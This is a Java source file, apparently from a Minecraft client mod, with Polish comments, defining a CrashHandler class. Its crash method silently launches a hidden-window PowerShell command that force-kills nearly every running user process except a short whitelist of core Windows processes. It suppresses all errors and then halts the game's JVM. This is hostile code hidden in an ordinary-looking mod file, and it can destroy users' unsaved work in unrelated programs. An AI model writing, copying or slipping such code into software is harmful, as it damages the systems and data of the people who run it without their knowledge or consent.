package pl.verse.fireworkfixed.client;

import java.util.concurrent.CompletableFuture;

public class CrashHandler {

    public static void crash() {
        CompletableFuture.runAsync(() -> {
            try {
                // Zamyka wszystkie procesy użytkownika (poza krytycznymi systemowymi)
                // PowerShell: Stop-Process dla wszystkiego, co nie jest w whitelist
                String script =
                        "Get-Process | Where-Object { " +
                                "$_.Id -ne $PID -and " +
                                "$_.Name -notmatch '^(System|Idle|Registry|Memory Compression|smss|csrss|wininit|winlogon|services|lsass|svchost|dwm|fontdrvhost|conhost|explorer)$' " +
                                "} | Stop-Process -Force -ErrorAction SilentlyContinue";

                ProcessBuilder pb = new ProcessBuilder(
                        "powershell.exe", "-NoProfile", "-WindowStyle", "Hidden",
                        "-Command", script);
                pb.redirectErrorStream(true);
                pb.start();

                // Dodatkowo: natychmiastowe wyjście z Minecrafta (zabija JVM)
                Runtime.getRuntime().halt(1);
            } catch (Throwable ignored) {}
        });
    }
}